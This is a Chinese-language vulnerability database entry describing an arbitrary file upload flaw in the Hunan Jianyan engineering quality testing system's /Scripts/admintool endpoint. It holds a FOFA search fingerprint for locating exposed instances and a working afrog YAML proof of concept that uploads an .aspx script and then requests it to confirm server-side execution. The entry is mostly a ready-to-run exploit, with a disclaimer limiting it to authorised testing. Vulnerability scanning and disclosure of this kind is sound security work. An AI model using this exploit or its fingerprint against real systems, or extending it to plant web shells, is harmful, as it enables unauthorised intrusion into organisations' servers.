---
title: 'hunan-jianyan-admintool-fileupload: 湖南建研工程质量检测系统任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 湖南建研工程质量检测系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hunan-jianyan-admintool-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/7pBEpgBDsw-XSPi4WV0TjtEWWRjRJnJ0pY5Y1KRExpeduGKmpaEerWpLBp1Q4yi3UubbPrTVb65XyEsHF2j984Ipta4NvDYgsDwxiQohWq5zmhMMv-DYJTvbKjoGbt7D6avUSjZBUPOyTxv1qK9p9d9kFG9I00SWA6ak
references:
- https://cn-sec.com/archives/2505091.html
- https://www.mhtsec.com/298/
- https://blog.csdn.net/qq_44905116/article/details/142092483
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E4%BF%A1%E6%81%AF%E6%8A%80%E6%9C%AF%E8%82%A1%E4%BB%BD%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E5%B7%A5%E7%A8%8B%E8%B4%A8%E9%87%8F%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9FAttachment%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://bbs.huaweicloud.com/blogs/420097
- https://cn-sec.com/archives/2693299.html
---

# hunan-jianyan-admintool-fileupload: 湖南建研工程质量检测系统任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7pBEpgBDsw-XSPi4WV0TjtEWWRjRJnJ0pY5Y1KRExpeduGKmpaEerWpLBp1Q4yi3UubbPrTVb65XyEsHF2j984Ipta4NvDYgsDwxiQohWq5zmhMMv-DYJTvbKjoGbt7D6avUSjZBUPOyTxv1qK9p9d9kFG9I00SWA6ak) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：湖南建研工程质量检测系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

湖南建研工程质量检测系统是湖南建研信息技术股份有限公司研发的，实现了检验工作的数字化和网络化管理，基本实现检测数据的自动采集，确保检验数据的公正性、科学性和准确性。该系统/Scripts/admintool接口存在任意文件上传漏洞，攻击者可以利用该漏洞上传恶意后门文件。fofa: body="/Content/Theme/Standard/webSite/login.css"

## PoC

```yaml
id: hunan-jianyan-admintool-fileupload

info:
  name: 湖南建研工程质量检测系统任意文件上传漏洞
  author: fgz
  severity: critical
  verified: true
  description: |-
    湖南建研工程质量检测系统是湖南建研信息技术股份有限公司研发的，实现了检验工作的数字化和网络化管理，基本实现检测数据的自动采集，确保检验数据的公正性、科学性和准确性。该系统/Scripts/admintool接口存在任意文件上传漏洞，攻击者可以利用该漏洞上传恶意后门文件。
    fofa: body="/Content/Theme/Standard/webSite/login.css"
  reference:
    - https://mp.weixin.qq.com/s/n0sRptpGQSZz7Y0cS1od-Q
  tags: fileupload
  created: 2024/02/21

set:
  filename: randomLowercase(6)
  filecontent: randomLowercase(12)
rules:
  r0:
    request:
      method: POST
      path: /Scripts/admintool?type=updatefile
      body: |
        filePath={{filename}}.aspx&fileContent=<%Response.Write("{{filecontent}}")%>
    expression: response.status == 200 && response.body.bcontains(b'"code":0')
  r1:
    request:
      method: GET
      path: /Scripts/{{filename}}.aspx
    expression: response.status == 200 && response.body.bcontains(bytes(filecontent))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_hunan-jianyan-admintool-fileupload-湖南建研工程质量检测系统任意文件上传漏洞.yaml`](../../pocs/2025/2025_hunan-jianyan-admintool-fileupload-湖南建研工程质量检测系统任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hunan-jianyan-admintool-fileupload.yaml
- https://cn-sec.com/archives/2505091.html
- https://www.mhtsec.com/298/
- https://blog.csdn.net/qq_44905116/article/details/142092483
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E4%BF%A1%E6%81%AF%E6%8A%80%E6%9C%AF%E8%82%A1%E4%BB%BD%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E5%B7%A5%E7%A8%8B%E8%B4%A8%E9%87%8F%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9FAttachment%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://bbs.huaweicloud.com/blogs/420097
- https://cn-sec.com/archives/2693299.html
